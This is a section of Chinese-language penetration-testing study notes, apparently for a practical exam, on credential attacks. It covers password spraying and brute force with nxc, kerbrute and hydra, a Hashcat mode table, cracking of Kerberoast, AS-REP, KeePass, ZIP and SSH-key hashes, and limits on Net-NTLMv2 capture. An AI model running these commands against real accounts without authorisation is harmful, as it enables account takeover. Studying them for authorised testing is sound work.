# 3. 密碼與憑證

<a id="sec-3"></a>

## 3.0 憑證決策卡

```text
一組帳密 → credential stuffing：SSH / SMB / WinRM / RDP / DB / Web
帳號清單 + 少數密碼 → password spraying，先確認 lockout/policy
只有 username → targeted test，最後才做少量 brute force
NTLM hash → Pass-the-Hash 或離線破解，先確認 context
其他 hash → 判斷格式後離線破解，再回測明文密碼
私鑰 → chmod 600、直接登入，有 passphrase 才轉 hash 破解
```

- 帳密用正確 context 記錄：`DOMAIN\USER`、`USER@DOMAIN`、`./USER`、`<HOST>\USER`。
- `admin:admin`、`Administrator:Administrator`、`<USER>:<USER>`、服務名與主機名變形只做少量預設檢查。
- Web 登入成功不代表 SMB/WinRM 成功。每個服務都記錄 `success`、權限與 context。
- 新帳密一律回測合理登入面。短時間無結果就回到枚舉，停止無限爆破。

## 3.1 密碼攻擊類型

```text
Brute force        → 少數帳號、多個密碼；lockout 風險最高
Password spraying → 多個帳號、同一個或少數密碼；先查 policy
Credential stuffing → 已知帳密跨服務回測；注意 local/domain context
```

Targeted guessing 只用 username、hostname、服務名等線索組小字典。NTLM PtH 與其他 hash 的
界線放在 3.3、3.5。

## 3.2 線上測試與密碼潑灑

先確認 lockout 與錯誤回應，再選服務。AD 不要對單一帳號高速跑整本 `rockyou.txt`。

```bash
# 建立含常見預設使用者的測試清單，再加入枚舉出的帳號
printf '%s\n' Administrator admin '<USER>' >> users.txt

# 少量 password spray。讓 nxc 跑完整份目標，不在第一個成功後停止
nxc smb <TARGETS> -u users.txt -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success
nxc winrm <TARGETS> -u users.txt -p '<PASSWORD>' -d '<DOMAIN>' --continue-on-success

# Kerberos spray。先確認 domain、DNS 與 lockout policy
kerbrute passwordspray -d <DOMAIN> users.txt '<PASSWORD>'
```

一般服務只有在有明確帳號、錯誤訊息與無 lockout 風險時才測 Hydra：

```bash
# SSH：低執行緒、少量目標
hydra -l <USER> -P <WORDLIST> ssh://<IP> -t 4

# HTTP form：依實際欄位與失敗字串修改
hydra -l <USER> -P <WORDLIST> <IP> http-post-form \
  '/login.php:user=^USER^&pass=^PASS^:Login failed'
```

拿到明文帳密後，固定回噴：

```text
SMB shares → WinRM → RDP → SSH → FTP → Web login → MSSQL/MySQL → LDAP/Kerberos
```

## 3.3 Hash 類型與常用 Hashcat mode

| 類型 | Hashcat mode | 來源 / 用途 | 能否直接 PtH |
| :--- | :---: | :--- | :--- |
| Windows NTLM / SAM | `1000` | `secretsdump`、SAM、LSASS | 可以，前提是帳號與權限正確 |
| Net-NTLMv2 | `5600` | direct authentication capture | 不可以，只能離線破解 |
| DCC2 / MSCache v2 | `2100` | cached domain logon | 不可以，破解後回測 |
| Kerberoast TGS | `13100` | SPN service account | 不可以，破解成服務帳密 |
| AS-REP | `18200` | `DONT_REQ_PREAUTH` user | 不可以，破解成使用者密碼 |
| KeePass database | `13400` | `keepass2john` | 不適用，離線破解 |
| SSH private key | `22921` | `ssh2john` | 不適用，有 passphrase 才破解 |
| ZIP archive | `17225` | `zip2john` | 不適用，離線破解 |

```bash
# 通用 hash cracking
john --wordlist=/usr/share/wordlists/rockyou.txt <HASHFILE>
hashcat -m <MODE> <HASHFILE> /usr/share/wordlists/rockyou.txt

# Kerberoast / AS-REP
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt

# KeePass / ZIP
keepass2john <DATABASE>.kdbx > keepass.hash
zip2john <ARCHIVE>.zip > zip.hash
hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt
hashcat -m 17225 zip.hash /usr/share/wordlists/rockyou.txt
```

## 3.4 SSH private key passphrase

沒有 passphrase 的 key 直接登入。看到加密 key 才轉 hash。`ssh2john` 產出的格式用 John 通常比較穩。

```bash
# 修正私鑰權限並先嘗試登入
chmod 600 id_rsa
ssh -i id_rsa <USER>@<TARGET_IP>

# 有 passphrase 時轉換與破解
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
john --show id_rsa.hash
```

如果 Kali 沒有 `ssh2john` command，改用 `/usr/share/john/ssh2john.py` 轉換：

```bash
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
```

## 3.5 Net-NTLMv2、DCC2 與 NTLM 的界線

- `NTLM` 來自 SAM/LSASS，可依前提做 PtH，也可離線破解。
- `Net-NTLMv2` 是網路驗證交換資料，只能離線破解。本筆記不把 poisoning/relay 當成預設路徑。
- `DCC2/MSCache v2` 是本機 cached domain logon，只能離線破解，不能直接 PtH。

```bash
# Net-NTLMv2 只做離線破解
hashcat -m 5600 netntlmv2.hash /usr/share/wordlists/rockyou.txt

# DCC2 只放 $DCC2$10240#alice#0123... hash 本體
hashcat -m 2100 dcc2.txt /usr/share/wordlists/rockyou.txt
```

成功破解後才拿明文 `password` 回測 SMB、WinRM、RDP、MSSQL、Web 與 AD。hash 類型和登入 context 分開記錄。

### Direct authentication capture 的界線

Responder 可以用，不代表 poisoning 可以用。考場只保留目標明確連到你指定 IP／URL 的
direct authentication，例如 client-side 題目中的 `\\<KALI_IP>\share`。不要回應
LLMNR、NBT-NS 或 mDNS 廣播，也不要把抓到的 Net-NTLMv2 拿去 relay。

```text
目標明確連到 Kali IP/URL → capture → 保存原始 Net-NTLMv2 → 離線破解
名稱解析廣播 → 不回應、不假冒 hostname
```

抓到的 Net-NTLMv2 仍使用 mode `5600`，破解出明文後才回到 credential reuse 流程。
